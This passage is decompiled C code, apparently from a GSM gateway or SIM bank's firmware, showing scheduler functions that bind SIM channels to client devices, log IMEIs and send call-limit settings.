              *(int *)(piVar4[0x15] + 0x8c) = *(int *)(piVar4[0x15] + 0x8c) + 1;
              if (0xfffffff0 < *(uint *)(piVar4[0x15] + 0x8c)) {
                clear_sim_binding_count(param_1,(short)piVar4[8]);
              }
              stop_timer(piVar4[6]);
              *(undefined1 *)(piVar4 + 0x24) = *(undefined1 *)(piVar4[0x15] + 0x90);
              piVar2[0x16] = piVar2[0x15];
              piVar4[0x16] = piVar4[0x15];
              send_sys_state(*(undefined4 *)(param_1 + 0x2c),(short)piVar2[8],
                             *(undefined4 *)(piVar2[0x15] + 0x1c),piVar2[7],"channel bind");
              send_sys_state(*(undefined4 *)(param_1 + 0x2c),(short)piVar4[8],
                             *(undefined4 *)(piVar4[0x15] + 0x1c),piVar4[7],"channel bind");
              send_dev_state(*(undefined4 *)(param_1 + 0x2c),piVar2[7],
                             *(undefined1 *)((int)piVar2 + 0x26),0x14);
              send_dev_state(*(undefined4 *)(param_1 + 0x2c),piVar2[7],
                             *(undefined1 *)((int)piVar2 + 0x26),0x1e);
              if (local_scheduler != 0) {
                set_module_state(piVar2[7],"Logout");
              }
              if (((char)piVar2[0x24] == '\x02') && (*(int *)(piVar2[0x15] + 0x50) != 0)) {
                dlog(0,"_scheduler","scheduler.c",0x90,"cli%d imei=%s",piVar2[7],
                     *(undefined4 *)(piVar2[0x15] + 0x50));
                uVar5 = 0xffffffff;
                pcVar6 = *(char **)(piVar2[0x15] + 0x50);
                goto code_r0x08051a41;
              }
              if ((char)piVar2[0x24] == '\x01') {
                send_ctl_msg(piVar2,0x2a,0,0,1);
                goto LAB_08051b6b;
              }
              if ((char)piVar2[0x24] != '\x03') goto LAB_08051b6b;
              if (*(int *)(piVar2[0x15] + 0x50) != 0) {
                uVar5 = 0xffffffff;
                pcVar6 = *(char **)(piVar2[0x15] + 0x50);
                goto code_r0x08051afa;
              }
              if (*(int *)(piVar2[0x15] + 0x50) == 0) {
                send_ctl_msg(piVar2,0x2a,0,0,1);
              }
              goto LAB_08051b6b;
            }
            break;
          }
        }
      }
    }
    else {
      piVar2[0x17] = 0;
      local_44[0x17] = 0;
      send_sys_state(*(undefined4 *)(*local_44 + 0x2c),(short)local_44[8],local_44[7],0,
                     "SIM sleep 0");
      local_44[0x15] = (int)piVar2;
      local_44[0x23] = local_44[0x23] + 1;
      if (0xfffffff0 < (uint)local_44[0x23]) {
        clear_sim_binding_count(param_1,(short)local_44[8]);
      }
      *(undefined2 *)(local_44 + 0x22) = *(undefined2 *)((int)piVar2 + 0x22);
      piVar2[0x15] = (int)local_44;
      piVar2[0x16] = (int)local_44;
      *(char *)(piVar2 + 0x24) = (char)local_44[0x24];
      send_sys_state(*(undefined4 *)(param_1 + 0x2c),(short)local_44[8],local_44[7],piVar2[7],
                     "channel bind");
      send_dev_state(*(undefined4 *)(param_1 + 0x2c),piVar2[7],*(undefined1 *)((int)piVar2 + 0x26),
                     0x14);
      send_dev_state(*(undefined4 *)(param_1 + 0x2c),piVar2[7],*(undefined1 *)((int)piVar2 + 0x26),
                     0x1e);
      if (local_scheduler != 0) {
        set_module_state(piVar2[7],"Logout");
      }
      if (((char)piVar2[0x24] == '\x02') && (*(int *)(piVar2[0x15] + 0x50) != 0)) {
        dlog(0,"_scheduler","scheduler.c",0x7f,"cli%d imei=%s",piVar2[7],
             *(undefined4 *)(piVar2[0x15] + 0x50));
        uVar5 = 0xffffffff;
        pcVar6 = *(char **)(piVar2[0x15] + 0x50);
        do {
          if (uVar5 == 0) break;
          uVar5 = uVar5 - 1;
          cVar1 = *pcVar6;
          pcVar6 = pcVar6 + 1;
        } while (cVar1 != '\0');
        send_ctl_msg(piVar2,0x2b,*(undefined4 *)(piVar2[0x15] + 0x50),~uVar5 - 1,1);
      }
      else if ((char)piVar2[0x24] == '\x01') {
        send_ctl_msg(piVar2,0x2a,0,0,1);
      }
      else if ((char)piVar2[0x24] == '\x03') {
        if (*(int *)(piVar2[0x15] + 0x50) == 0) {
          if (*(int *)(piVar2[0x15] + 0x50) == 0) {
            send_ctl_msg(piVar2,0x2a,0,0,1);
          }
        }
        else {
          uVar5 = 0xffffffff;
          pcVar6 = *(char **)(piVar2[0x15] + 0x50);
          do {
            if (uVar5 == 0) break;
            uVar5 = uVar5 - 1;
            cVar1 = *pcVar6;
            pcVar6 = pcVar6 + 1;
          } while (cVar1 != '\0');
          send_ctl_msg(piVar2,0x2b,*(undefined4 *)(piVar2[0x15] + 0x50),~uVar5 - 1,1);
        }
      }
      send_ctl_msg(piVar2,0x28,0,0,1);
      local_38 = -1;
      local_34 = 0xffffffff;
      if (*(int *)(piVar2[0x15] + 0x84) != 0) {
        local_38 = *(int *)(*(int *)(piVar2[0x15] + 0x84) + 0x1c);
        local_34 = *(undefined4 *)(*(int *)(piVar2[0x15] + 0x84) + 0x20);
      }
      dlog(0,"_scheduler","scheduler.c",0x7f,
           "cli%d limit_t=%d unit=%d sch_rm_time=%d sch_rm_count=%d no_ring_limit=%d no_answer_limit=%d short_call_limit=%d short_time=%d"
           ,piVar2[7],*(undefined4 *)(piVar2[0x15] + 0x6c),*(undefined4 *)(piVar2[0x15] + 0x70),
           local_38,local_34,(int)*(char *)(piVar2[0x15] + 0x74),(int)*(char *)(piVar2[0x15] + 0x75)
           ,(int)*(char *)(piVar2[0x15] + 0x76),(int)*(char *)(piVar2[0x15] + 0x77));
      send_limit_time(piVar2,0x2d,*(undefined4 *)(piVar2[0x15] + 0x6c),
                      *(undefined4 *)(piVar2[0x15] + 0x70),local_38,local_34,
                      (int)*(char *)(piVar2[0x15] + 0x74),(int)*(char *)(piVar2[0x15] + 0x75),
                      (int)*(char *)(piVar2[0x15] + 0x76),(int)*(char *)(piVar2[0x15] + 0x77),1);
      if (local_38 == -1) {
        local_90 = -1;
      }
      else {
        local_90 = local_38 / 0x3c;
      }
      if (*(int *)(piVar2[0x15] + 0x6c) == -1) {
        local_8c = -1;
      }
      else {
        local_8c = *(int *)(piVar2[0x15] + 0x6c) / 0x3c;
      }
      send_dev_called_time
                (*(undefined4 *)(param_1 + 0x2c),piVar2[7],local_8c,local_90,local_34,0,0,0);
    }
  }
  goto LAB_08052296;
  while( true ) {
    uVar5 = uVar5 - 1;
    cVar1 = *pcVar6;
    pcVar6 = pcVar6 + 1;
    if (cVar1 == '\0') break;
code_r0x08051afa:
    if (uVar5 == 0) break;
  }
  send_ctl_msg(piVar2,0x2b,*(undefined4 *)(piVar2[0x15] + 0x50),~uVar5 - 1,1);
  goto LAB_08051b6b;
  while( true ) {
    uVar5 = uVar5 - 1;
    cVar1 = *pcVar6;
    pcVar6 = pcVar6 + 1;
    if (cVar1 == '\0') break;
code_r0x08051a41:
    if (uVar5 == 0) break;
  }
  send_ctl_msg(piVar2,0x2b,*(undefined4 *)(piVar2[0x15] + 0x50),~uVar5 - 1,1);
LAB_08051b6b:
  send_ctl_msg(piVar2,0x28,0,0,1);
  local_28 = -1;
  local_24 = 0xffffffff;
  if (*(int *)(piVar2[0x15] + 0x84) != 0) {
    local_28 = *(int *)(*(int *)(piVar2[0x15] + 0x84) + 0x1c);
    local_24 = *(undefined4 *)(*(int *)(piVar2[0x15] + 0x84) + 0x20);
  }
  dlog(0,"_scheduler","scheduler.c",0x90,
       "cli%d limit_t=%d unit=%d sch_rm_time=%d sch_rm_count=%d no_ring_limit=%d no_answer_limit=%d short_call_limit=%d short_time=%d"
       ,piVar2[7],*(undefined4 *)(piVar2[0x15] + 0x6c),*(undefined4 *)(piVar2[0x15] + 0x70),local_28
       ,local_24,(int)*(char *)(piVar2[0x15] + 0x74),(int)*(char *)(piVar2[0x15] + 0x75),
       (int)*(char *)(piVar2[0x15] + 0x76),(int)*(char *)(piVar2[0x15] + 0x77));
  send_limit_time(piVar2,0x2d,*(undefined4 *)(piVar2[0x15] + 0x6c),
                  *(undefined4 *)(piVar2[0x15] + 0x70),local_28,local_24,
                  (int)*(char *)(piVar2[0x15] + 0x74),(int)*(char *)(piVar2[0x15] + 0x75),
                  (int)*(char *)(piVar2[0x15] + 0x76),(int)*(char *)(piVar2[0x15] + 0x77),1);
  if (local_28 == -1) {
    local_7c = -1;
  }
  else {
    local_7c = local_28 / 0x3c;
  }
  if (*(int *)(piVar2[0x15] + 0x6c) == -1) {
    local_78 = -1;
  }
  else {
    local_78 = *(int *)(piVar2[0x15] + 0x6c) / 0x3c;
  }
  send_dev_called_time(*(undefined4 *)(param_1 + 0x2c),piVar2[7],local_78,local_7c,local_24,0,0,0);
  send_dev_state(*(undefined4 *)(param_1 + 0x2c),piVar4[7],*(undefined1 *)((int)piVar4 + 0x26),0x14)
  ;
  send_dev_state(*(undefined4 *)(param_1 + 0x2c),piVar4[7],*(undefined1 *)((int)piVar4 + 0x26),0x1e)
  ;
  if (local_scheduler != 0) {
    set_module_state(piVar4[7],"Logout");
  }
  if (((char)piVar4[0x24] == '\x02') && (*(int *)(piVar4[0x15] + 0x50) != 0)) {
    dlog(0,"_scheduler","scheduler.c",0x90,"cli%d imei=%s",piVar4[7],
         *(undefined4 *)(piVar4[0x15] + 0x50));
    uVar5 = 0xffffffff;
    pcVar6 = *(char **)(piVar4[0x15] + 0x50);
    do {
      if (uVar5 == 0) break;
      uVar5 = uVar5 - 1;
      cVar1 = *pcVar6;
      pcVar6 = pcVar6 + 1;
    } while (cVar1 != '\0');
    send_ctl_msg(piVar4,0x2b,*(undefined4 *)(piVar4[0x15] + 0x50),~uVar5 - 1,1);
  }
  else if ((char)piVar4[0x24] == '\x01') {
    send_ctl_msg(piVar4,0x2a,0,0,1);
  }
  else if ((char)piVar4[0x24] == '\x03') {
    if (*(int *)(piVar4[0x15] + 0x50) == 0) {
      if (*(int *)(piVar4[0x15] + 0x50) == 0) {
        send_ctl_msg(piVar4,0x2a,0,0,1);
      }
    }
    else {
      uVar5 = 0xffffffff;
      pcVar6 = *(char **)(piVar4[0x15] + 0x50);
      do {
        if (uVar5 == 0) break;
        uVar5 = uVar5 - 1;
        cVar1 = *pcVar6;
        pcVar6 = pcVar6 + 1;
      } while (cVar1 != '\0');
      send_ctl_msg(piVar4,0x2b,*(undefined4 *)(piVar4[0x15] + 0x50),~uVar5 - 1,1);
    }
  }
  send_ctl_msg(piVar4,0x28,0,0,1);
  local_1c = -1;
  local_18 = 0xffffffff;
  if (*(int *)(piVar4[0x15] + 0x84) != 0) {
    local_1c = *(int *)(*(int *)(piVar4[0x15] + 0x84) + 0x1c);
    local_18 = *(undefined4 *)(*(int *)(piVar4[0x15] + 0x84) + 0x20);
  }
  dlog(0,"_scheduler","scheduler.c",0x90,
       "cli%d limit_t=%d unit=%d sch_rm_time=%d sch_rm_count=%d no_ring_limit=%d no_answer_limit=%d short_call_limit=%d short_time=%d"
       ,piVar4[7],*(undefined4 *)(piVar4[0x15] + 0x6c),*(undefined4 *)(piVar4[0x15] + 0x70),local_1c
       ,local_18,(int)*(char *)(piVar4[0x15] + 0x74),(int)*(char *)(piVar4[0x15] + 0x75),
       (int)*(char *)(piVar4[0x15] + 0x76),(int)*(char *)(piVar4[0x15] + 0x77));
  send_limit_time(piVar4,0x2d,*(undefined4 *)(piVar4[0x15] + 0x6c),
                  *(undefined4 *)(piVar4[0x15] + 0x70),local_1c,local_18,
                  (int)*(char *)(piVar4[0x15] + 0x74),(int)*(char *)(piVar4[0x15] + 0x75),
                  (int)*(char *)(piVar4[0x15] + 0x76),(int)*(char *)(piVar4[0x15] + 0x77),1);
  if (local_1c == -1) {
    local_68 = -1;
  }
  else {
    local_68 = local_1c / 0x3c;
  }
  if (*(int *)(piVar4[0x15] + 0x6c) == -1) {
    local_64 = -1;
  }
  else {
    local_64 = *(int *)(piVar4[0x15] + 0x6c) / 0x3c;
  }
  send_dev_called_time(*(undefined4 *)(param_1 + 0x2c),piVar4[7],local_64,local_68,local_18,0,0,0);
LAB_08052296:
  local_58 = datalist_next(local_58);
  goto LAB_080522a4;
}



/* FUNCTION scheduler @ 080522b9 */

void scheduler(int param_1)

{
  stop_timer(*(undefined4 *)(param_1 + 0x34));
  stop_timer(*(undefined4 *)(param_1 + 0x30));
  _scheduler(param_1);
  start_timer(*(undefined4 *)(param_1 + 0x34),0xffffffff);
  start_timer(*(undefined4 *)(param_1 + 0x30),0xffffffff);
  dump_idle_cli(param_1);
  return;
}



/* FUNCTION scheduler_force @ 0805231f */

void scheduler_force(int param_1)

{
  char cVar1;
  int *piVar2;
  int iVar3;
  int *piVar4;
  uint uVar5;
  char *pcVar6;
  int local_90;
  int local_8c;
  int local_7c;
  int local_78;
  int local_68;
  int local_64;
  int local_58;
  int local_54;
  int local_50;
  int *local_44;
  uint local_40;
  int local_38;
  undefined4 local_34;
  int local_28;
  undefined4 local_24;
  int local_1c;
  undefined4 local_18;
  
  stop_timer(*(undefined4 *)(param_1 + 0x34));
  local_58 = datalist_first(*(undefined4 *)(param_1 + 0x20));
LAB_0805370e:
  if (local_58 == 0) {
    dump_idle_cli(param_1);
    return;
  }
  piVar2 = (int *)datalist_itdata(local_58);
  iVar3 = get_group_by_id((short)piVar2[8]);
  if ((((iVar3 != 0) && (*(char *)(iVar3 + 0x1d) != '\0')) && (piVar2[0x15] == 0)) &&
     ((piVar2[0x17] == 0 && ((short)piVar2[8] != 0)))) {
    local_44 = (int *)0x0;
    local_40 = 0;
    for (local_54 = datalist_first(*(undefined4 *)(param_1 + 0x1c)); local_54 != 0;
        local_54 = datalist_next(local_54)) {
      piVar4 = (int *)datalist_itdata(local_54);
      if (((piVar4[0x15] == 0) && (piVar4[0x17] == 0)) &&
         (((char)piVar4[0x1f] != '\0' &&
          (((piVar4[0x1b] != 0 && ((short)piVar4[8] == (short)piVar2[8])) &&
           ((int *)piVar2[0x16] != piVar4)))))) {
        if (local_44 == (int *)0x0) {
          local_40 = piVar4[0x23];
          local_44 = piVar4;
        }
        else if ((uint)piVar4[0x23] < local_40) {
          local_44 = piVar4;
        }
      }
    }
    if (local_44 == (int *)0x0) {
      if (((piVar2[0x16] != 0) && (*(char *)(piVar2[0x16] + 0x7c) != '\0')) &&
         ((*(int *)(piVar2[0x16] + 0x6c) != 0 && (*(int *)(piVar2[0x16] + 0x54) == 0)))) {
        for (local_50 = datalist_first(*(undefined4 *)(param_1 + 0x20)); local_50 != 0;
            local_50 = datalist_next(local_50)) {
          piVar4 = (int *)datalist_itdata(local_50);
          if ((((piVar4 != piVar2) && (piVar4[0x15] == 0)) &&
              ((piVar4[0x16] != 0 &&
               (((*(int *)(piVar4[0x16] + 0x54) == 0 && (*(char *)(piVar4[0x16] + 0x7c) == '\0')) &&
                (*(int *)(piVar4[0x16] + 0x6c) == 0)))))) &&
             ((piVar4[0x17] == 0 && ((short)piVar4[8] == (short)piVar2[8])))) {
            if ((piVar4[0x16] != 0) && (piVar2[0x16] != 0)) {
              piVar2[0x17] = 0;
              piVar2[0x15] = piVar4[0x16];
              *(undefined4 *)(piVar2[0x15] + 0x5c) = 0;
              send_sys_state(*(undefined4 *)(*piVar2 + 0x2c),(short)piVar2[8],
                             *(undefined4 *)(piVar2[0x15] + 0x1c),0,"SIM sleep 0");
              *(int **)(piVar2[0x15] + 0x54) = piVar2;
              *(undefined2 *)(piVar2[0x15] + 0x88) = *(undefined2 *)((int)piVar2 + 0x22);
              *(int *)(piVar2[0x15] + 0x8c) = *(int *)(piVar2[0x15] + 0x8c) + 1;
              *(undefined1 *)(piVar2 + 0x24) = *(undefined1 *)(piVar2[0x15] + 0x90);
              if (0xfffffff0 < *(uint *)(piVar2[0x15] + 0x8c)) {
                clear_sim_binding_count(param_1,(short)piVar2[8]);
              }
              stop_timer(piVar2[6]);
              piVar4[0x17] = 0;
              piVar4[0x15] = piVar2[0x16];
              *(undefined4 *)(piVar4[0x15] + 0x5c) = 0;
              send_sys_state(*(undefined4 *)(*piVar4 + 0x2c),(short)piVar4[8],
                             *(undefined4 *)(piVar4[0x15] + 0x1c),0,"SIM sleep 0");
              *(int **)(piVar4[0x15] + 0x54) = piVar4;
              *(undefined2 *)(piVar4[0x15] + 0x88) = *(undefined2 *)((int)piVar4 + 0x22);
              *(int *)(piVar4[0x15] + 0x8c) = *(int *)(piVar4[0x15] + 0x8c) + 1;
              if (0xfffffff0 < *(uint *)(piVar4[0x15] + 0x8c)) {
                clear_sim_binding_count(param_1,(short)piVar4[8]);
              }
              stop_timer(piVar4[6]);
              *(undefined1 *)(piVar4 + 0x24) = *(undefined1 *)(piVar4[0x15] + 0x90);
              piVar2[0x16] = piVar2[0x15];
              piVar4[0x16] = piVar4[0x15];
              send_sys_state(*(undefined4 *)(param_1 + 0x2c),(short)piVar2[8],
                             *(undefined4 *)(piVar2[0x15] + 0x1c),piVar2[7],"channel bind");
              send_sys_state(*(undefined4 *)(param_1 + 0x2c),(short)piVar4[8],
                             *(undefined4 *)(piVar4[0x15] + 0x1c),piVar4[7],"channel bind");
              send_dev_state(*(undefined4 *)(param_1 + 0x2c),piVar2[7],
                             *(undefined1 *)((int)piVar2 + 0x26),0x14);
              send_dev_state(*(undefined4 *)(param_1 + 0x2c),piVar2[7],
                             *(undefined1 *)((int)piVar2 + 0x26),0x1e);
              if (local_scheduler != 0) {
                set_module_state(piVar2[7],"Logout");
              }
              if (((char)piVar2[0x24] == '\x02') && (*(int *)(piVar2[0x15] + 0x50) != 0)) {
                dlog(0,"scheduler_force","scheduler.c",0xcf,"cli%d imei=%s",piVar2[7],
                     *(undefined4 *)(piVar2[0x15] + 0x50));
                uVar5 = 0xffffffff;
                pcVar6 = *(char **)(piVar2[0x15] + 0x50);
                goto code_r0x08052eab;
              }
              if ((char)piVar2[0x24] == '\x01') {
                send_ctl_msg(piVar2,0x2a,0,0,1);
                goto LAB_08052fd5;
              }
              if ((char)piVar2[0x24] != '\x03') goto LAB_08052fd5;
              if (*(int *)(piVar2[0x15] + 0x50) != 0) {
                uVar5 = 0xffffffff;
                pcVar6 = *(char **)(piVar2[0x15] + 0x50);
                goto code_r0x08052f64;
              }
              if (*(int *)(piVar2[0x15] + 0x50) == 0) {
                send_ctl_msg(piVar2,0x2a,0,0,1);
              }
              goto LAB_08052fd5;
            }
            break;
          }
        }
      }
    }
    else {
      piVar2[0x17] = 0;
      local_44[0x17] = 0;
      send_sys_state(*(undefined4 *)(*local_44 + 0x2c),(short)local_44[8],local_44[7],0,
                     "SIM sleep 0");
      local_44[0x15] = (int)piVar2;
      local_44[0x23] = local_44[0x23] + 1;
      if (0xfffffff0 < (uint)local_44[0x23]) {
        clear_sim_binding_count(param_1,(short)local_44[8]);
      }
      *(undefined2 *)(local_44 + 0x22) = *(undefined2 *)((int)piVar2 + 0x22);
      piVar2[0x15] = (int)local_44;
      piVar2[0x16] = (int)local_44;
      *(char *)(piVar2 + 0x24) = (char)local_44[0x24];
      send_sys_state(*(undefined4 *)(param_1 + 0x2c),(short)local_44[8],local_44[7],piVar2[7],
                     "channel bind");
      send_dev_state(*(undefined4 *)(param_1 + 0x2c),piVar2[7],*(undefined1 *)((int)piVar2 + 0x26),
                     0x14);
      send_dev_state(*(undefined4 *)(param_1 + 0x2c),piVar2[7],*(undefined1 *)((int)piVar2 + 0x26),
                     0x1e);
      if (local_scheduler != 0) {
        set_module_state(piVar2[7],"Logout");
      }
      if (((char)piVar2[0x24] == '\x02') && (*(int *)(piVar2[0x15] + 0x50) != 0)) {
        dlog(0,"scheduler_force","scheduler.c",0xc0,"cli%d imei=%s",piVar2[7],
             *(undefined4 *)(piVar2[0x15] + 0x50));
        uVar5 = 0xffffffff;
        pcVar6 = *(char **)(piVar2[0x15] + 0x50);
        do {
          if (uVar5 == 0) break;
          uVar5 = uVar5 - 1;
          cVar1 = *pcVar6;
          pcVar6 = pcVar6 + 1;
        } while (cVar1 != '\0');
        send_ctl_msg(piVar2,0x2b,*(undefined4 *)(piVar2[0x15] + 0x50),~uVar5 - 1,1);
      }
      else if ((char)piVar2[0x24] == '\x01') {
        send_ctl_msg(piVar2,0x2a,0,0,1);
      }
      else if ((char)piVar2[0x24] == '\x03') {
        if (*(int *)(piVar2[0x15] + 0x50) == 0) {
          if (*(int *)(piVar2[0x15] + 0x50) == 0) {
            send_ctl_msg(piVar2,0x2a,0,0,1);
          }
        }
        else {
          uVar5 = 0xffffffff;
          pcVar6 = *(char **)(piVar2[0x15] + 0x50);
          do {
            if (uVar5 == 0) break;
            uVar5 = uVar5 - 1;
            cVar1 = *pcVar6;
            pcVar6 = pcVar6 + 1;
          } while (cVar1 != '\0');
          send_ctl_msg(piVar2,0x2b,*(undefined4 *)(piVar2[0x15] + 0x50),~uVar5 - 1,1);
        }
      }
      send_ctl_msg(piVar2,0x28,0,0,1);
      local_38 = -1;
      local_34 = 0xffffffff;
      if (*(int *)(piVar2[0x15] + 0x84) != 0) {
        local_38 = *(int *)(*(int *)(piVar2[0x15] + 0x84) + 0x1c);
        local_34 = *(undefined4 *)(*(int *)(piVar2[0x15] + 0x84) + 0x20);
      }
      dlog(0,"scheduler_force","scheduler.c",0xc0,
           "cli%d limit_t=%d unit=%d sch_rm_time=%d sch_rm_count=%d no_ring_limit=%d no_answer_limit=%d short_call_limit=%d short_time=%d"
           ,piVar2[7],*(undefined4 *)(piVar2[0x15] + 0x6c),*(undefined4 *)(piVar2[0x15] + 0x70),
           local_38,local_34,(int)*(char *)(piVar2[0x15] + 0x74),(int)*(char *)(piVar2[0x15] + 0x75)
           ,(int)*(char *)(piVar2[0x15] + 0x76),(int)*(char *)(piVar2[0x15] + 0x77));
      send_limit_time(piVar2,0x2d,*(undefined4 *)(piVar2[0x15] + 0x6c),
                      *(undefined4 *)(piVar2[0x15] + 0x70),local_38,local_34,
                      (int)*(char *)(piVar2[0x15] + 0x74),(int)*(char *)(piVar2[0x15] + 0x75),
                      (int)*(char *)(piVar2[0x15] + 0x76),(int)*(char *)(piVar2[0x15] + 0x77),1);
      if (local_38 == -1) {
        local_90 = -1;
      }
      else {
        local_90 = local_38 / 0x3c;
      }
      if (*(int *)(piVar2[0x15] + 0x6c) == -1) {
        local_8c = -1;
      }
      else {
        local_8c = *(int *)(piVar2[0x15] + 0x6c) / 0x3c;
      }
      send_dev_called_time
                (*(undefined4 *)(param_1 + 0x2c),piVar2[7],local_8c,local_90,local_34,0,0,0);
    }
  }
  goto LAB_08053700;
  while( true ) {
    uVar5 = uVar5 - 1;
    cVar1 = *pcVar6;
    pcVar6 = pcVar6 + 1;
    if (cVar1 == '\0') break;
code_r0x08052f64:
    if (uVar5 == 0) break;
  }
  send_ctl_msg(piVar2,0x2b,*(undefined4 *)(piVar2[0x15] + 0x50),~uVar5 - 1,1);
  goto LAB_08052fd5;
  while( true ) {
    uVar5 = uVar5 - 1;
    cVar1 = *pcVar6;
    pcVar6 = pcVar6 + 1;
    if (cVar1 == '\0') break;
code_r0x08052eab:
    if (uVar5 == 0) break;
  }
  send_ctl_msg(piVar2,0x2b,*(undefined4 *)(piVar2[0x15] + 0x50),~uVar5 - 1,1);
LAB_08052fd5:
  send_ctl_msg(piVar2,0x28,0,0,1);
  local_28 = -1;
  local_24 = 0xffffffff;
  if (*(int *)(piVar2[0x15] + 0x84) != 0) {
    local_28 = *(int *)(*(int *)(piVar2[0x15] + 0x84) + 0x1c);
    local_24 = *(undefined4 *)(*(int *)(piVar2[0x15] + 0x84) + 0x20);
  }
  dlog(0,"scheduler_force","scheduler.c",0xcf,
       "cli%d limit_t=%d unit=%d sch_rm_time=%d sch_rm_count=%d no_ring_limit=%d no_answer_limit=%d short_call_limit=%d short_time=%d"
       ,piVar2[7],*(undefined4 *)(piVar2[0x15] + 0x6c),*(undefined4 *)(piVar2[0x15] + 0x70),local_28
       ,local_24,(int)*(char *)(piVar2[0x15] + 0x74),(int)*(char *)(piVar2[0x15] + 0x75),
       (int)*(char *)(piVar2[0x15] + 0x76),(int)*(char *)(piVar2[0x15] + 0x77));
  send_limit_time(piVar2,0x2d,*(undefined4 *)(piVar2[0x15] + 0x6c),
                  *(undefined4 *)(piVar2[0x15] + 0x70),local_28,local_24,
                  (int)*(char *)(piVar2[0x15] + 0x74),(int)*(char *)(piVar2[0x15] + 0x75),
                  (int)*(char *)(piVar2[0x15] + 0x76),(int)*(char *)(piVar2[0x15] + 0x77),1);
  if (local_28 == -1) {
    local_7c = -1;
  }
  else {
    local_7c = local_28 / 0x3c;
  }
  if (*(int *)(piVar2[0x15] + 0x6c) == -1) {
    local_78 = -1;
  }
  else {
    local_78 = *(int *)(piVar2[0x15] + 0x6c) / 0x3c;
  }
  send_dev_called_time(*(undefined4 *)(param_1 + 0x2c),piVar2[7],local_78,local_7c,local_24,0,0,0);
  send_dev_state(*(undefined4 *)(param_1 + 0x2c),piVar4[7],*(undefined1 *)((int)piVar4 + 0x26),0x14)
  ;
  send_dev_state(*(undefined4 *)(param_1 + 0x2c),piVar4[7],*(undefined1 *)((int)piVar4 + 0x26),0x1e)
  ;
  if (local_scheduler != 0) {
    set_module_state(piVar4[7],"Logout");
  }
  if (((char)piVar4[0x24] == '\x02') && (*(int *)(piVar4[0x15] + 0x50) != 0)) {
    dlog(0,"scheduler_force","scheduler.c",0xcf,"cli%d imei=%s",piVar4[7],
         *(undefined4 *)(piVar4[0x15] + 0x50));
    uVar5 = 0xffffffff;
    pcVar6 = *(char **)(piVar4[0x15] + 0x50);
    do {
      if (uVar5 == 0) break;
      uVar5 = uVar5 - 1;
      cVar1 = *pcVar6;
      pcVar6 = pcVar6 + 1;
    } while (cVar1 != '\0');
    send_ctl_msg(piVar4,0x2b,*(undefined4 *)(piVar4[0x15] + 0x50),~uVar5 - 1,1);
  }
  else if ((char)piVar4[0x24] == '\x01') {
    send_ctl_msg(piVar4,0x2a,0,0,1);
  }
  else if ((char)piVar4[0x24] == '\x03') {
    if (*(int *)(piVar4[0x15] + 0x50) == 0) {
      if (*(int *)(piVar4[0x15] + 0x50) == 0) {
        send_ctl_msg(piVar4,0x2a,0,0,1);
      }
    }
    else {
      uVar5 = 0xffffffff;
      pcVar6 = *(char **)(piVar4[0x15] + 0x50);
      do {
        if (uVar5 == 0) break;
        uVar5 = uVar5 - 1;
        cVar1 = *pcVar6;
        pcVar6 = pcVar6 + 1;
      } while (cVar1 != '\0');
      send_ctl_msg(piVar4,0x2b,*(undefined4 *)(piVar4[0x15] + 0x50),~uVar5 - 1,1);
    }
  }
  send_ctl_msg(piVar4,0x28,0,0,1);
  local_1c = -1;
  local_18 = 0xffffffff;
  if (*(int *)(piVar4[0x15] + 0x84) != 0) {
    local_1c = *(int *)(*(int *)(piVar4[0x15] + 0x84) + 0x1c);
    local_18 = *(undefined4 *)(*(int *)(piVar4[0x15] + 0x84) + 0x20);
  }
  dlog(0,"scheduler_force","scheduler.c",0xcf,
       "cli%d limit_t=%d unit=%d sch_rm_time=%d sch_rm_count=%d no_ring_limit=%d no_answer_limit=%d short_call_limit=%d short_time=%d"
       ,piVar4[7],*(undefined4 *)(piVar4[0x15] + 0x6c),*(undefined4 *)(piVar4[0x15] + 0x70),local_1c
       ,local_18,(int)*(char *)(piVar4[0x15] + 0x74),(int)*(char *)(piVar4[0x15] + 0x75),
       (int)*(char *)(piVar4[0x15] + 0x76),(int)*(char *)(piVar4[0x15] + 0x77));
  send_limit_time(piVar4,0x2d,*(undefined4 *)(piVar4[0x15] + 0x6c),
                  *(undefined4 *)(piVar4[0x15] + 0x70),local_1c,local_18,
                  (int)*(char *)(piVar4[0x15] + 0x74),(int)*(char *)(piVar4[0x15] + 0x75),
                  (int)*(char *)(piVar4[0x15] + 0x76),(int)*(char *)(piVar4[0x15] + 0x77),1);
  if (local_1c == -1) {
    local_68 = -1;
  }
  else {
    local_68 = local_1c / 0x3c;
  }
  if (*(int *)(piVar4[0x15] + 0x6c) == -1) {
    local_64 = -1;
  }
  else {
    local_64 = *(int *)(piVar4[0x15] + 0x6c) / 0x3c;
  }
  send_dev_called_time(*(undefined4 *)(param_1 + 0x2c),piVar4[7],local_64,local_68,local_18,0,0,0);
LAB_08053700:
  local_58 = datalist_next(local_58);
  goto LAB_0805370e;
}



/* FUNCTION scheduler_force2 @ 0805372e */

void scheduler_force2(int param_1)

{
  char cVar1;
  int *piVar2;
  int iVar3;
  int *piVar4;
  uint uVar5;
  char *pcVar6;
  int local_90;
  int local_8c;
  int local_7c;
  int local_78;
  int local_68;
  int local_64;
  int local_58;
  int local_54;
  int local_50;
  int *local_44;
  uint local_40;
  int local_38;
  undefined4 local_34;
  int local_28;
  undefined4 local_24;
  int local_1c;
  undefined4 local_18;
  
  local_58 = datalist_first(*(undefined4 *)(param_1 + 0x20));
LAB_08054b05:
  if (local_58 == 0) {
    dump_idle_cli(param_1);
    return;
  }
  piVar2 = (int *)datalist_itdata(local_58);
  iVar3 = get_group_by_id((short)piVar2[8]);
  if ((((iVar3 != 0) && (*(char *)(iVar3 + 0x1d) != '\0')) && (piVar2[0x15] == 0)) &&
     ((piVar2[0x17] == 0 && ((short)piVar2[8] != 0)))) {
    local_44 = (int *)0x0;
    local_40 = 0;
    for (local_54 = datalist_first(*(undefined4 *)(param_1 + 0x1c)); local_54 != 0;
        local_54 = datalist_next(local_54)) {
      piVar4 = (int *)datalist_itdata(local_54);
      if (((piVar4[0x15] == 0) && ((short)piVar4[8] == (short)piVar2[8])) &&
         (((char)piVar4[0x1f] != '\0' && ((piVar4[0x1b] != 0 && ((int *)piVar2[0x16] != piVar4))))))
      {
        if (local_44 == (int *)0x0) {
          local_40 = piVar4[0x23];
          local_44 = piVar4;
        }
        else if ((uint)piVar4[0x23] < local_40) {
          local_44 = piVar4;
        }
      }
    }
    if (local_44 == (int *)0x0) {
      if ((((piVar2[0x16] != 0) && (*(char *)(piVar2[0x16] + 0x7c) != '\0')) &&
